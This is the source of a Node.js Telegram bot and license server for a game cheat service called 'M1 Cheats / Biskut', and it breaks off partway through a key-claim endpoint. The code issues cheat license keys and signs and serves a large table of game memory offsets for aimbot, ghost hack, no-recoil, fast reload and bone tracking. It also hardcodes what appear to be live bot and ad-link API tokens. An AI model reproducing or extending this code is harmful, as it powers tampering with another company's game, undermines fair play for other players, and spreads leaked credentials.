// ============================================================================
// M1 CHEATS / BISKUT — FULL HARDENED SERVER (Merged)
// ============================================================================
const TelegramBot = require('node-telegram-bot-api');
const express = require('express');
const bodyParser = require('body-parser');
const mongoose = require('mongoose');
const crypto = require('crypto');
const cors = require('cors');
const fs = require('fs');
const path = require('path');

// --- APNI DETAILS YAHAN DAALEIN ---
const TOKEN = process.env.BOT_TOKEN || '8896652566:AAGS9oPW8sRZ-5964-Js4whQdYGPNuD443Q';
const MAIN_OWNER_ID = 1834775993;

const MONGO_URI = process.env.MONGO_URI || 'YOUR_MONGODB_ATLAS_CONNECTION_STRING_HERE';
const PORT = process.env.PORT || 3000;

const AROLINKS_API_KEY = process.env.AROLINKS_API_KEY || 'ad0491fe393247ceeea006bbb9e13239be255e94';
const VPLINK_API_TOKEN = process.env.VPLINK_API_TOKEN || '4ff088f9e7aa57f04dd35730bc817b0510e3fe3a';
const CLAIM_PAGE_URL = process.env.CLAIM_PAGE_URL || 'https://m1cheats-freekey.netlify.app/';
const LINK2_TASK_URL = process.env.LINK2_TASK_URL || 'https://arolinks.com/';

const COOLDOWN_MS = 12 * 60 * 60 * 1000;
const CLOCK_DRIFT_TOLERANCE_MS = 5 * 60 * 1000;

// ============================================================
// SECURITY: STRICT ENV SECRETS & CRYPTO
// ============================================================
function requireEnv(name, minLen = 32) {
  const v = process.env[name];
  if (!v || v.length < minLen) throw new Error(`FATAL: env var ${name} missing or shorter than ${minLen}`);
  return v;
}

const SESSION_SECRET      = requireEnv('SESSION_SECRET', 32);
const INTERNAL_API_SECRET = requireEnv('INTERNAL_API_SECRET', 32);
const C2_SECRET           = requireEnv('C2_SECRET', 32);
const LINK_SECRET         = requireEnv('LINK_SECRET', 32);
const OFFSETS_HMAC_SECRET = requireEnv('OFFSETS_HMAC_SECRET', 32);
const ED25519_PRIVATE_KEY = requireEnv('ED25519_PRIVATE_KEY', 100);
const ED25519_PUBLIC_KEY  = requireEnv('ED25519_PUBLIC_KEY', 100);

function normalizePem(pem) {
  if (!pem) return pem;
  let s = pem.trim();
  if (s.startsWith('"') && s.endsWith('"')) s = s.slice(1, -1);
  s = s.replace(/\\n/g, '\n');
  return s;
}

console.log('PRIV_LEN:', ED25519_PRIVATE_KEY.length, 'PUB_LEN:', ED25519_PUBLIC_KEY.length);
console.log('PRIV_START:', JSON.stringify(ED25519_PRIVATE_KEY.slice(0, 50)));
console.log('PUB_START:', JSON.stringify(ED25519_PUBLIC_KEY.slice(0, 50)));

let edPrivKey, edPubKey;
try {
  edPrivKey = crypto.createPrivateKey(normalizePem(ED25519_PRIVATE_KEY));
  edPubKey  = crypto.createPublicKey(normalizePem(ED25519_PUBLIC_KEY));
  console.log('✅ Ed25519 keys loaded OK');
} catch (e) {
  console.error('❌ ED25519_KEY_PARSE_ERROR:', e.message);
  throw e;
}

let MIN_CLIENT_VERSION = process.env.MIN_CLIENT_VERSION || '1.0.1';
const UPDATE_URL = process.env.UPDATE_URL || '';

function edSign(msg) {
  return crypto.sign(null, Buffer.from(msg, 'utf8'), edPrivKey).toString('base64');
}

function compareVersions(a, b) {
  const pa = String(a || '0.0.0').split('.').map(x => parseInt(x, 10) || 0);
  const pb = String(b || '0.0.0').split('.').map(x => parseInt(x, 10) || 0);
  for (let i = 0; i < Math.max(pa.length, pb.length); i++) {
    const x = pa[i] || 0, y = pb[i] || 0;
    if (x > y) return 1;
    if (x < y) return -1;
  }
  return 0;
}

function makeSessionToken() {
  return crypto.randomBytes(32).toString('hex');
}

function currentOffsetsHash() {
  return crypto.createHash('sha256').update(JSON.stringify(OFFSETS)).digest('hex');
}

function deriveSessionKey(token, key, hwid) {
  return crypto.createHash('sha256')
    .update(SESSION_SECRET)
    .update(String(token))
    .update(String(key).trim().toUpperCase())
    .update(String(hwid))
    .digest();
}

function encryptAesGcm(plaintext, key32) {
  const iv = crypto.randomBytes(12);
  const cipher = crypto.createCipheriv('aes-256-gcm', key32, iv);
  const ct = Buffer.concat([cipher.update(plaintext, 'utf8'), cipher.final()]);
  return {
    iv: iv.toString('base64'),
    ct: ct.toString('base64'),
    tag: cipher.getAuthTag().toString('base64')
  };
}

// ============================================================
// PANELS
// ============================================================
const PANEL_NOCTURN = 'NOCTURN';
const VALID_PANELS = ['DEFAULT', 'PAID_V2', 'NOCTURN'];

// ============================================================
// OFFSETS SYNC
// ============================================================
const OFFSETS = {
  "RVA_PhysicsScene_Raycast_Origin_Dir_HitInfo_Dist_Mask_Qti": 0xA0B1044,
  "RVA_PhysicsScene_RaycastExtraMask_Origin_Dir_HitInfo_Dist_ExtraMask_Qti": 0xA0B1308,
  "RVA_Physics_Raycast_Origin_Dir_HitInfo_Dist_Mask_Qti": 0xA0B0F6C,
  "RVA_PhysicsScene_Raycast_Origin_Dir_Dist_Mask_Qti": 0xA0B0B58,
  "RVA_PhysicsScene_Internal_Raycast": 0xA0BD858,
  "RVA_PhysicsScene_Internal_RaycastExtraMask": 0xA0BD958,
  "AimExecPC": 0x72F1318, "AimRotation": 0x1CB4,
  "GameFacade": 0xAACF380, "GameFacade_P2": 0xB8,
  "BaseGame_Match": 0x90, "CurrentObserve": 0x100, "ObserverPlayer": 0x30,
  "BaseGame_Timer": 0x18, "GhostHack": 0x894,
  "Match_PlayerDict": 0x128, "Match_LocalPlayer": 0xD8,
  "Dict_Entries": 0x18, "Dict_Count": 0x20, "Dict_ArrayHeader": 0x20,
  "Dict_EntryStride": 0x18, "Dict_EntryValue": 0x10, "Dict_EntryKey": 0x8,
  "Dict_EntryStrideV4": 0x10, "Dict_EntryValueFloat": 0xC,
  "List_Items": 0x10, "List_Size": 0x18, "Str_Length": 0x10, "Str_Chars": 0x14,
  "Player_Rotation": 0x1CB4, "Player_HeadTF": 0x728, "Player_FootTF": 0x750,
  "Player_Camera": 0x718, "Player_IsFiring": 0x8D0, "Player_HP": 0x7F0,
  "Player_IsDead": 0x7C, "Player_Avatar": 0x7F8, "Player_HedColider": 0x7C0,
  "Player_ColWrite": 0x80, "Player_DeathInfo": 0x26E8, "Player_IsBot": 0x520,
  "Player_Name": 0x518,
  "Avatar_Uma": 0x138, "Uma_Visible": 0x109, "Uma_Data": 0x28, "UmaData_Skip": 0x81,
  "Camera_Follow": 0x30, "Camera_IntPtr": 0x10, "Camera_Matrix": 0x100,
  "HP_List": 0x28, "HP_Entry": 0x18, "HP_Value": 0x2C,
  "Player_BulletInfo": 0xF28, "Bullet_SpawnPos": 0x4C, "Bullet_DirWrite": 0x40,
  "MainCameraFallback": 0x468, "WeaponInstance": 0x680, "ReloadInstance": 0x788,
  "InventoryManager": 0x7C8, "StatusStruct": 0x1B98,
  "MatchIsRunning": 0xC8, "GameFacade_IsMatchStarted": 0x211,
  "Player_SpineTF": 0x748, "Player_RootTF": 0x730, "Player_IsKnocked": 0xE8,
  "Player_TransformType": 0x11DC, "WeaponData": 0x88, "WeaponRecoil": 0x18,
  "sAim1": 0x8C8, "sAim2": 0xF30, "sAim3": 0x40, "sAim4": 0x40,
  "CallSetAimRotationCount": 0x898,
  "IsGrounded": 0xD0, "CurrentGroundState": 0xD0, "LastGroundState": 0x110,
  "Velocity": 0x17C, "BHNEFIPKOMG": 0x24, "InSnowSlideWayDashing": 0x24E8,
  "m_RightOffset": 0xA0, "m_UpOffset": 0xA4, "FOVOffset": 0x84, "RunSpeedUpScale": 0x2C8,
  "Engine_BaseGamePtr": 0xB8, "Engine_Match": 0x90, "Engine_Dictionary": 0xC8,
  "Engine_EntityList": 0x18, "Engine_TimeService": 0x20, "Engine_TimeServiceSpeed": 0x2C,
  "Cam_FollowCamera": 0x718, "Cam_CameraObject": 0x30,
  "Cam_RawCameraData": 0x10, "Cam_ViewMatrix": 0x100,
  "Transform_TransformToObj": 0x10, "Transform_ObjToIndex": 0x40,
  "Transform_ObjToMatrix": 0x38, "Transform_MatrixList": 0x18,
  "Transform_MatrixIndices": 0x20, "Transform_MatrixSize": 0x30, "Transform_IndexSize": 0x4,
  "Player_MainCamera": 0x468, "Player_WeaponInstance": 0x680, "Player_ReloadInstance": 0x788,
  "Player_AvatarManager": 0x7F8, "Player_StatusStruct": 0x1B98,
  "Player_IsSpectating": 0x7C, "Player_HeadCollider": 0x7C0,
  "Player_AimTargetWrite": 0x80, "Player_FiringState": 0x8D0,
  "Player_ViewRotation": 0x1CB4, "Player_ClientBotCheck": 0x520,
  "Player_NamePtr": 0x518, "Player_InventoryManager": 0x7C8,
  "Player_AimingInfo": 0xF28, "Player_AimingInfoStartPos": 0x4C,
  "Player_AimingInfoDirection": 0x40,
  "Player_HealthChain1": 0x7F0, "Player_HealthChain2": 0x28, "Player_HealthChain3": 0x18,
  "Player_HealthValue": 0x2C, "Player_IsDead2": 0x7C,
  "Player_HeadTF2": 0x728, "Player_FootTF2": 0x750,
  "Weapon_WeaponData": 0x28, "Weapon_RecoilValue": 0x18, "Weapon_FastReloadTrigger": 0x111,
  "Status_StatusData": 0x20, "Status_StateID": 0x10,
  "Avatar_UmaSimple": 0x138, "Avatar_IsVisible2": 0x109,
  "Avatar_UmaData": 0x28, "Avatar_IsDead": 0x81,
  "Inventory_ActiveItem": 0xA0, "Inventory_WeaponComponent": 0x80,
  "Inventory_NoRecoil": 0x18, "Inventory_ItemData": 0x28, "Inventory_WeaponId": 0x40,
  "Bones_Head": 0x728, "Bones_Chest": 0x738, "Bones_Hip": 0x730, "Bones_Feet": 0x750,
  "Bones_Neck": 0x740, "Bones_Spine": 0x748,
  "Bones_LeftShoulder": 0x790, "Bones_RightShoulder": 0x798,
  "Bones_LeftHand": 0x7A8, "Bones_RightHand": 0x7A0,
  "Bones_LeftAnkle": 0x760, "Bones_RightAnkle": 0x768,
  "Bones_Breast": 0x738, "Bones_Root": 0x730,
  "Bones_LeftToe": 0x760, "Bones_RightToe": 0x768,
  "Bones_RightForeArm": 0x7A8, "Bones_LeftForeArm": 0x7B0,
  "PlayerAttributes": 0x7F0, "ShootNoReload": 0x111,
  "GameFacade_BaseGame": 0x0, "GameFacade_MatchGame": 0x8,
  "GameFacade_IsPCClient": 0x50, "GameFacade_LocalUID": 0x58,
  "GameFacade_UIModelSpectator": 0x328,
  "Player_TeamModeID": 0x4B4, "Player_AimAssist": 0x6C0,
  "Player_BigHeadComponent": 0x818, "Player_PhysicalCCT": 0x2E0,
  "Player_BoneAdapter": 0x16D8, "BoneAdapter_Dict": 0x10, "BoneAdapter_List": 0x18,
  "ADMNGLOGIDL_Transform": 0x10, "Attributes_Owner": 0x20, "Attributes_Dict": 0x28,
  "Camera_RightOffset": 0x78, "Camera_UpOffset": 0x7C,
  "Camera_BackOffset": 0x80, "Camera_FOVOffset": 0x84,
};

function offsetsSign(msg) {
  return crypto.createHmac('sha256', OFFSETS_HMAC_SECRET).update(msg).digest('hex');
}

// ============================================================
// TIME HELPERS
// ============================================================
function serverNow() { return Date.now(); }

function parseDuration(input) {
  const DEFAULT_MS = 30 * 24 * 60 * 60 * 1000;
  if (input === null || input === undefined || input === '') {
    return { ms: DEFAULT_MS, raw: '30d', days: 30, hours: 720, unit: 'd' };
  }
  if (typeof input === 'number') {
    if (!Number.isFinite(input) || input <= 0) return null;
    const days = Math.max(1, Math.floor(input));
    return { ms: days * 86400000, raw: `${days}d`, days, hours: days * 24, unit: 'd' };
  }
  const str = String(input).trim().toLowerCase();
  if (!str) return parseDuration(null);
  if (/^\d+$/.test(str)) {
    const days = Math.max(1, parseInt(str, 10));
    return { ms: days * 86400000, raw: `${days}d`, days, hours: days * 24, unit: 'd' };
  }
  const match = str.match(/^(\d+(?:\.\d+)?)\s*(s|m|h|d|w)$/);
  if (!match) return null;
  const value = parseFloat(match[1]);
  if (!Number.isFinite(value) || value <= 0) return null;
  const unit = match[2];
  const multipliers = { s: 1000, m: 60000, h: 3600000, d: 86400000, w: 604800000 };
  const ms = Math.max(1000, Math.round(value * multipliers[unit]));
  return { ms, raw: `${match[1]}${unit}`, days: ms / 86400000, hours: ms / 3600000, unit };
}

function formatDurationLabel(parsed) {
  if (!parsed) return '?';
  if (parsed.unit === 'h') return `${Math.round(parsed.hours * 100) / 100}h`;
  if (parsed.unit === 'm') return `${Math.round((parsed.ms / 60000) * 100) / 100}m`;
  if (parsed.unit === 's') return `${Math.round((parsed.ms / 1000) * 100) / 100}s`;
  if (parsed.unit === 'w') return `${Math.round((parsed.ms / 604800000) * 100) / 100}w`;
  return `${Math.round(parsed.days * 100) / 100}d`;
}

function formatRemainingTime(ms) {
  if (!Number.isFinite(ms) || ms <= 0) return 'Expired';
  const totalSeconds = Math.floor(ms / 1000);
  const days = Math.floor(totalSeconds / 86400);
  const hours = Math.floor((totalSeconds % 86400) / 3600);
  const minutes = Math.floor((totalSeconds % 3600) / 60);
  const seconds = totalSeconds % 60;
  const parts = [];
  if (days > 0) parts.push(`${days}d`);
  if (hours > 0 || days > 0) parts.push(`${hours}h`);
  if (minutes > 0 || hours > 0 || days > 0) parts.push(`${minutes}m`);
  parts.push(`${seconds}s`);
  return parts.join(' ');
}

function calculateCredits(durationMs) {
  const MS_PER_DAY = 24 * 60 * 60 * 1000;
  return Math.max(1, Math.ceil(durationMs / MS_PER_DAY));
}

function computeKeyRemaining(keyData) {
  if (keyData.isPaused) return Math.max(0, keyData.pausedRemainingTime || 0);
  return Math.max(0, keyData.expiry - serverNow());
}

function buildKeyStatus(keyData) {
  const now = serverNow();
  const remainingMs = computeKeyRemaining(keyData);
  return {
    key: keyData.key,
    panel: keyData.panel || 'DEFAULT',
    isPaused: !!keyData.isPaused,
    expired: remainingMs <= 0,
    serverTime: now,
    expiresAt: keyData.expiry,
    createdAt: keyData.createdAt || null,
    remainingMs,
    remainingText: formatRemainingTime(remainingMs),
    hwid: keyData.hwid || null,
    createdBy: keyData.createdBy,
    deviceLimit: keyData.deviceLimit || '1'
  };
}

function escapeHTML(text) {
  if (!text) return '';
  return String(text)
    .replace(/&/g, '&amp;')
    .replace(/</g, '&lt;')
    .replace(/>/g, '&gt;')
    .replace(/"/g, '&quot;')
    .replace(/'/g, '&#39;');
}

// ============================================================
// DEVICE LIMIT HELPERS
// ============================================================
function parseDeviceLimit(raw, isOwner) {
  if (!isOwner) return '1';
  const s = String(raw || '').trim().toLowerCase();
  if (s === 'unlimited' || s === 'inf' || s === 'infinite') return 'unlimited';
  const n = parseInt(s, 10);
  if (Number.isFinite(n) && n >= 1) return String(Math.min(n, 10000));
  return '1';
}

function isUnlimitedLimit(limit) {
  return String(limit || '').toLowerCase() === 'unlimited';
}

function getMaxDevices(limit) {
  if (isUnlimitedLimit(limit)) return Infinity;
  const n = parseInt(limit, 10);
  return Number.isFinite(n) && n >= 1 ? n : 1;
}

function deviceLimitLabel(limit) {
  if (isUnlimitedLimit(limit)) return 'Unlimited';
  const n = getMaxDevices(limit);
  return n === 1 ? '1 Device' : `${n} Devices`;
}

// ============================================================
// BOT SETUP
// ============================================================
const bot = new TelegramBot(TOKEN, {
  polling: { interval: 300, autoStart: true, params: { timeout: 10 } }
});

bot.on('polling_error', (err) => {
  console.error('Polling error:', err.code || err.message);
  if (err.code === 'ETELEGRAM' && String(err.message).includes('409')) {
    setTimeout(() => {
      bot.stopPolling().then(() => bot.startPolling())
        .catch((e) => console.error('Restart polling failed:', e.message));
    }, 2000);
  }
});

const app = express();
app.use(cors());
app.use(bodyParser.json({ limit: '50mb' }));

app.get('/', (req, res) => {
  res.status(200).send('Biskut Key Generator Bot & License Server is Active and Running!');
});

// ============================================================
// MONGODB
// ============================================================
mongoose.connect(MONGO_URI)
  .then(() => console.log('Connected to MongoDB Atlas successfully!'))
  .catch(err => console.error('MongoDB Connection Error:', err));

const keySchema = new mongoose.Schema({
  key: { type: String, required: true, unique: true },
  panel: { type: String, default: 'DEFAULT' },
  expiry: { type: Number, required: true },
  createdAt: { type: Number, default: () => Date.now() },
  durationMs: { type: Number, default: null },
  durationLabel: { type: String, default: null },
  createdBy: { type: Number, required: true },
  hwid: { type: String, default: null },
  hwids: { type: [String], default: [] },
  isPaused: { type: Boolean, default: false },
  pausedRemainingTime: { type: Number, default: 0 },
  deviceLimit: { type: String, default: '1' }
});

const adminSchema = new mongoose.Schema({
  userId: { type: Number, required: true, unique: true },
  credits: { type: Number, default: 0 },
  panels: { type: [String], default: ['DEFAULT'] },
  addedAt: { type: Number, default: () => Date.now() },
  lastActiveAt: { type: Number, default: 0 }
});

const settingSchema = new mongoose.Schema({
  name: { type: String, required: true, unique: true },
  value: { type: String }
});

const freeSessionSchema = new mongoose.Schema({
  sessionId: { type: String, required: true, unique: true },
  token: { type: String, required: true },
  deviceHash: { type: String, default: null },
  deviceInfo: { type: Object, default: null },
  status: { type: String, default: 'pending' },
  issuedKey: { type: String, default: null },
  createdAt: { type: Number, default: () => Date.now() },
  expiresAt: { type: Number, required: true }
});

const deviceCooldownSchema = new mongoose.Schema({
  deviceHash: { type: String, required: true, unique: true },
  deviceInfo: { type: Object, default: null },
  lastGeneratedAt: { type: Number, required: true },
  lastKey: { type: String, default: null }
});

// SECURITY SCHEMAS (from hardened file)
const sessionSchema = new mongoose.Schema({
  token: { type: String, required: true, unique: true, index: true },
  key: { type: String, required: true, index: true },
  hwid: { type: String, required: true, index: true },
  codeHash: { type: String, default: null },
  issuedAt: { type: Number, default: () => Date.now() },
  expiresAt: { type: Number, required: true, index: true },
  revoked: { type: Boolean, default: false },
  lastHeartbeat: { type: Number, default: 0 },
  ip: { type: String, default: null }
});

const blacklistSchema = new mongoose.Schema({
  key: { type: String, index: true },
  hwid: { type: String, index: true },
  reason: { type: String, default: 'unknown' },
  addedAt: { type: Number, default: () => Date.now() }
});

const codeHashSchema = new mongoose.Schema({
  version: { type: String, required: true, unique: true },
  codeHash: { type: String, required: true },
  offsetsHash: { type: String, required: true },
  active: { type: Boolean, default: true },
  createdAt: { type: Number, default: () => Date.now() }
});

const KeyModel = mongoose.model('Key', keySchema);
const AdminModel = mongoose.model('Admin', adminSchema);
const SettingModel = mongoose.model('Setting', settingSchema);
const FreeSessionModel = mongoose.model('FreeSession', freeSessionSchema);
const DeviceCooldownModel = mongoose.model('DeviceCooldown', deviceCooldownSchema);
const SessionModel = mongoose.model('Session', sessionSchema);
const BlacklistModel = mongoose.model('Blacklist', blacklistSchema);
const CodeHashModel = mongoose.model('CodeHash', codeHashSchema);

// ============================================================
// HELPERS & SECURITY HELPERS
// ============================================================
async function isAdmin(userId) {
  if (userId === MAIN_OWNER_ID) return true;
  try {
    const admin = await AdminModel.findOne({ userId });
    return !!admin;
  } catch (e) { return false; }
}

function adminHasPanel(adminData, panel) {
  if (!adminData) return false;
  if (!Array.isArray(adminData.panels) || adminData.panels.length === 0) return false;
  if (adminData.panels.includes('ALL')) return true;
  return adminData.panels.map(p => String(p).toUpperCase()).includes(String(panel).toUpperCase());
}

async function isMaintenanceMode() {
  const setting = await SettingModel.findOne({ name: 'maintenance' });
  return setting && setting.value === 'true';
}

async function isOffsetsPaused() {
  const setting = await SettingModel.findOne({ name: 'offsets_paused' });
  return setting && setting.value === 'true';
}

async function setOffsetsPaused(paused) {
  await SettingModel.findOneAndUpdate(
    { name: 'offsets_paused' },
    { value: paused ? 'true' : 'false' },
    { upsert: true, new: true }
  );
}

function makeToken(sessionId) {
  return crypto.createHmac('sha256', LINK_SECRET).update(sessionId).digest('hex').slice(0, 24);
}

function normalizeDeviceHash(rawHash) {
  if (!rawHash || typeof rawHash !== 'string') return null;
  const clean = rawHash.trim().toLowerCase();
  return /^[a-f0-9]{16,128}$/.test(clean) ? clean : null;
}

async function checkDeviceCooldown(deviceHash) {
  if (!deviceHash) return { blocked: false };
  const record = await DeviceCooldownModel.findOne({ deviceHash });
  if (!record) return { blocked: false, record: null };
  const elapsed = serverNow() - record.lastGeneratedAt;
  if (elapsed < COOLDOWN_MS) {
    const remainingMs = COOLDOWN_MS - elapsed;
    return {
      blocked: true, remainingMs,
      remainingText: formatRemainingTime(remainingMs),
      nextAllowedAt: record.lastGeneratedAt + COOLDOWN_MS,
      record
    };
  }
  return { blocked: false, record };
}

async function isBlacklisted(key, hwid) {
  const or = [];
  if (key) or.push({ key: String(key).trim().toUpperCase() });
  if (hwid) or.push({ hwid: String(hwid) });
  if (!or.length) return false;
  return !!(await BlacklistModel.findOne({ $or: or }));
}

async function blacklistKeyAndHwid(key, hwid, reason) {
  const docs = [];
  if (key) docs.push({ key: String(key).trim().toUpperCase(), hwid: hwid || null, reason });
  if (hwid && !key) docs.push({ key: null, hwid: String(hwid), reason });
  if (docs.length) await BlacklistModel.insertMany(docs, { ordered: false }).catch(() => {});
  if (key) await SessionModel.updateMany({ key: String(key).trim().toUpperCase() }, { $set: { revoked: true } });
}

async function getActiveCodeHash() {
  return await CodeHashModel.findOne({ active: true }).sort({ createdAt: -1 });
}

// ============================================================
// KEY GENERATORS
// ============================================================
function generateRandomM1Key() {
  const chars = 'ABCDEFGHJKLMNPQRSTUVWXYZ23456789';
  const part = () => {
    let out = '';
    for (let i = 0; i < 4; i++) out += chars[crypto.randomInt(0, chars.length)];
    return out;
  };
  return `M1-${part()}-${part()}-${part()}`;
}

function generateRandomNocturnKey() {
  const chars = 'ABCDEFGHJKLMNPQRSTUVWXYZ23456789';
  const part = () => {
    let out = '';
    for (let i = 0; i < 4; i++) out += chars[crypto.randomInt(0, chars.length)];
    return out;
  };
  return `NOCTURN-${part()}-${part()}-${part()}`;
}

function makeUnique12hKey() {
  const p1 = crypto.randomBytes(2).toString('hex').toUpperCase();
  const p2 = crypto.randomBytes(2).toString('hex').toUpperCase();
  const p3 = crypto.randomBytes(2).toString('hex').toUpperCase();
  return `M1-12H-${p1}-${p2}-${p3}`;
}

function generateKeyForPanel(panel) {
  const p = String(panel || 'DEFAULT').toUpperCase();
  if (p === 'FREE_12H') return makeUnique12hKey();
  if (p === PANEL_NOCTURN) return generateRandomNocturnKey();
  return generateRandomM1Key();
}

async function createKeyInDb({ durationMs, durationLabel, panel = 'DEFAULT', createdBy, customKey = null, deviceLimit = '1' }) {
  const isOwner = (createdBy === MAIN_OWNER_ID);
  const safeDeviceLimit = parseDeviceLimit(deviceLimit, isOwner);
  const createdAt = serverNow();
  const expiryTime = createdAt + durationMs;
  const normalizedCustom = customKey ? String(customKey).trim().toUpperCase() : null;
  const normalizedPanel = String(panel || 'DEFAULT').toUpperCase();

  for (let attempt = 0; attempt < 6; attempt++) {
    const newKey = normalizedCustom || generateKeyForPanel(normalizedPanel);
    try {
      const doc = await KeyModel.create({
        key: newKey, panel: normalizedPanel, expiry: expiryTime, createdAt,
        durationMs, durationLabel, createdBy,
        hwid: null, hwids: [], isPaused: false, pausedRemainingTime: 0,
        deviceLimit: safeDeviceLimit
      });
      return { key: doc.key, expiry: expiryTime, createdAt, durationMs, durationLabel, panel: normalizedPanel, deviceLimit: safeDeviceLimit };
    } catch (err) {
      if (err.code !== 11000) throw err;
      if (normalizedCustom) throw new Error('Custom key already exists');
    }
  }
  throw new Error('Could not generate unique key');
}

async function createTwelveHourKeyInDb() {
  return createKeyInDb({
    durationMs: 12 * 60 * 60 * 1000,
    durationLabel: '12h',
    panel: 'DEFAULT',
    createdBy: MAIN_OWNER_ID,
    deviceLimit: '1'
  });
}

// ============================================================
// INTERNAL KEY ISSUE API
// ============================================================
function internalAuthOk(req) {
  const h = req.headers['x-internal-secret'];
  return typeof h === 'string' && h === INTERNAL_API_SECRET;
}

app.post('/api/internal/issue-key', async (req, res) => {
  if (!internalAuthOk(req)) return res.status(403).json({ success: false, message: 'forbidden' });
  try {
    const { durationMs, duration, panel, createdBy, orderId, customKey, deviceLimit } = req.body || {};

    let parsed = null;
    if (duration !== undefined && duration !== null && String(duration).trim() !== '') {
      parsed = parseDuration(duration);
    } else if (durationMs !== undefined && durationMs !== null) {
      const msNum = Number(durationMs);
      if (Number.isFinite(msNum) && msNum >= 1000) {
        const unit = msNum % 86400000 === 0 ? 'd' : (msNum % 3600000 === 0 ? 'h' : 'm');
        parsed = { ms: Math.round(msNum), days: msNum / 86400000, hours: msNum / 3600000, unit };
      }
    }
    if (!parsed || parsed.ms < 1000) {
      return res.json({ success: false, message: 'invalid duration or durationMs' });
    }
    const durationLabel = formatDurationLabel(parsed);
    const creatorId = Number(createdBy) || MAIN_OWNER_ID;
    const normalizedPanel = String(panel || 'DEFAULT').trim().toUpperCase() || 'DEFAULT';
    const effectiveDeviceLimit = parseDeviceLimit(deviceLimit, creatorId === MAIN_OWNER_ID);

    const created = await createKeyInDb({
      durationMs: parsed.ms, durationLabel, panel: normalizedPanel,
      createdBy: creatorId, customKey: customKey || null, deviceLimit: effectiveDeviceLimit
    });
    const now = serverNow();
    return res.json({
      success: true, key: created.key, panel: created.panel, deviceLimit: created.deviceLimit,
      durationLabel: created.durationLabel, expiresAt: created.expiry, serverTime: now,
      remainingMs: created.expiry - now, remainingText: formatRemainingTime(created.expiry - now),
      orderId: orderId || null
    });
  } catch (e) {
    return res.json({ success: false, message: e.message || 'key issue failed' });
  }
});

// ============================================================
// FREE 12H KEY API - LINK 1
// ============================================================
app.post('/api/free-key/start', async (req, res) => {
  try {
    if (await isMaintenanceMode()) return res.json({ success: false, message: 'Server maintenance mein hai, baad mein try karo.' });
    const deviceHash = normalizeDeviceHash(req.body?.deviceHash);
    const deviceInfo = req.body?.deviceInfo && typeof req.body.deviceInfo === 'object' ? req.body.deviceInfo : null;
    if (!deviceHash) return res.json({ success: false, message: 'Device info read nahi ho paya. Browser refresh karke try karo.' });
    const cooldown = await checkDeviceCooldown(deviceHash);
    if (cooldown.blocked) {
      return res.json({
        success: false, cooldown: true, remainingMs: cooldown.remainingMs,
        nextAllowedAt: cooldown.nextAllowedAt,
        message: `please wait 12hrs before generating new key (${cooldown.remainingText} remaining)`
      });
    }
    const now = serverNow();
    const sessionId = crypto.randomUUID();
    const token = makeToken(sessionId);
    const sep = CLAIM_PAGE_URL.includes('?') ? '&' : '?';
    const destinationUrl = `${CLAIM_PAGE_URL}${sep}sid=${encodeURIComponent(sessionId)}&tok=${encodeURIComponent(token)}`;
    const uniqueAlias = `m1_${Date.now().toString(36)}_${crypto.randomBytes(2).toString('hex')}`;
    const apiUrl = `https://arolinks.com/api?api=${encodeURIComponent(AROLINKS_API_KEY)}&url=${encodeURIComponent(destinationUrl)}&alias=${encodeURIComponent(uniqueAlias)}`;
    const response = await fetch(apiUrl);
    const data = await response.json();
    if (!data || data.status === 'error' || !data.shortenedUrl) {
      return res.json({ success: false, message: (data && data.message) || 'Arolinks short link create nahi ho paya.' });
    }
    await FreeSessionModel.create({
      sessionId, token, deviceHash, deviceInfo, status: 'pending', issuedKey: null,
      createdAt: now, expiresAt: now + (30 * 60 * 1000)
    });
    return res.json({ success: true, shortUrl: data.shortenedUrl, serverTime: now, link: 1 });
  } catch (e) {
    return res.json({ success: false, message: 'Server error while starting task.' });
  }
});

// ============================================================
// FREE 12H KEY API - LINK 2
// ============================================================
app.post('/api/free-key/start2', async (req, res) => {
  try {
    if (await isMaintenanceMode()) return res.json({ success: false, message: 'Server maintenance mein hai, baad mein try karo.' });
    const deviceHash = normalizeDeviceHash(req.body?.deviceHash);
    const deviceInfo = req.body?.deviceInfo && typeof req.body.deviceInfo === 'object' ? req.body.deviceInfo : null;
    if (!deviceHash) return res.json({ success: false, message: 'Device info read nahi ho paya. Browser refresh karke try karo.' });
    const cooldown = await checkDeviceCooldown(deviceHash);
    if (cooldown.blocked) {
      return res.json({
        success: false, cooldown: true, remainingMs: cooldown.remainingMs,
        nextAllowedAt: cooldown.nextAllowedAt,
        message: `please wait 12hrs before generating new key (${cooldown.remainingText} remaining)`
      });
    }
    const now = serverNow();
    const sessionId = crypto.randomUUID();
    const token = makeToken(sessionId);
    const sep = CLAIM_PAGE_URL.includes('?') ? '&' : '?';
    const destinationUrl = `${CLAIM_PAGE_URL}${sep}sid=${encodeURIComponent(sessionId)}&tok=${encodeURIComponent(token)}`;

    const vpUrl = `https://vplink.in/api?api=${encodeURIComponent(VPLINK_API_TOKEN)}&url=${encodeURIComponent(destinationUrl)}&format=text`;
    let shortUrl = null;
    let vpError = null;
    try {
      const vpRes = await fetch(vpUrl);
      const vpText = (await vpRes.text()).trim();
      if (vpText && !vpText.toLowerCase().includes('error') && vpText.startsWith('http')) {
        shortUrl = vpText;
      } else {
        vpError = vpText || 'VPLink returned empty';
      }
    } catch (e) {
      vpError = e.message || 'VPLink fetch failed';
    }

    if (!shortUrl) {
      const fallbackUrl = `${LINK2_TASK_URL}${LINK2_TASK_URL.includes('?') ? '&' : '?'}sid=${encodeURIComponent(sessionId)}&tok=${encodeURIComponent(token)}`;
      await FreeSessionModel.create({
        sessionId, token, deviceHash, deviceInfo, status: 'pending', issuedKey: null,
        createdAt: now, expiresAt: now + (30 * 60 * 1000)
      });
      return res.json({ success: true, shortUrl: fallbackUrl, serverTime: now, link: 2, vplinkFailed: true, vplinkError: vpError });
    }

    await FreeSessionModel.create({
      sessionId, token, deviceHash, deviceInfo, status: 'pending', issuedKey: null,
      createdAt: now, expiresAt: now + (30 * 60 * 1000)
    });
    return res.json({ success: true, shortUrl, serverTime: now, link: 2 });
  } catch (e) {
    return res.json({ success: false, message: 'Server error while starting Link 2 task.' });
  }
});

// ============================================================
// CLAIM
// ============================================================
app.post('/api/free-key/claim', async (req, res) => {
  try {
    if (await isMaintenanceMode()) return res.json({ success: false, message: 'Server maintenance mein hai.' });
    const { sid, tok } = req.body || {};
    const incomingDeviceHash = normalizeDeviceHash(req.body?.deviceHash);
    const incomingDeviceInfo = req.body?.deviceInfo && typeof req.body.deviceInfo === 'object' ? req.body.deviceInfo : null;
    if (!sid || !tok || makeToken(sid) !== tok) return res.json({ success: false, message: 'Invalid ya tampered session link!' });
    const session = await FreeSessionModel.findOne({ sessionId: sid, token: tok });
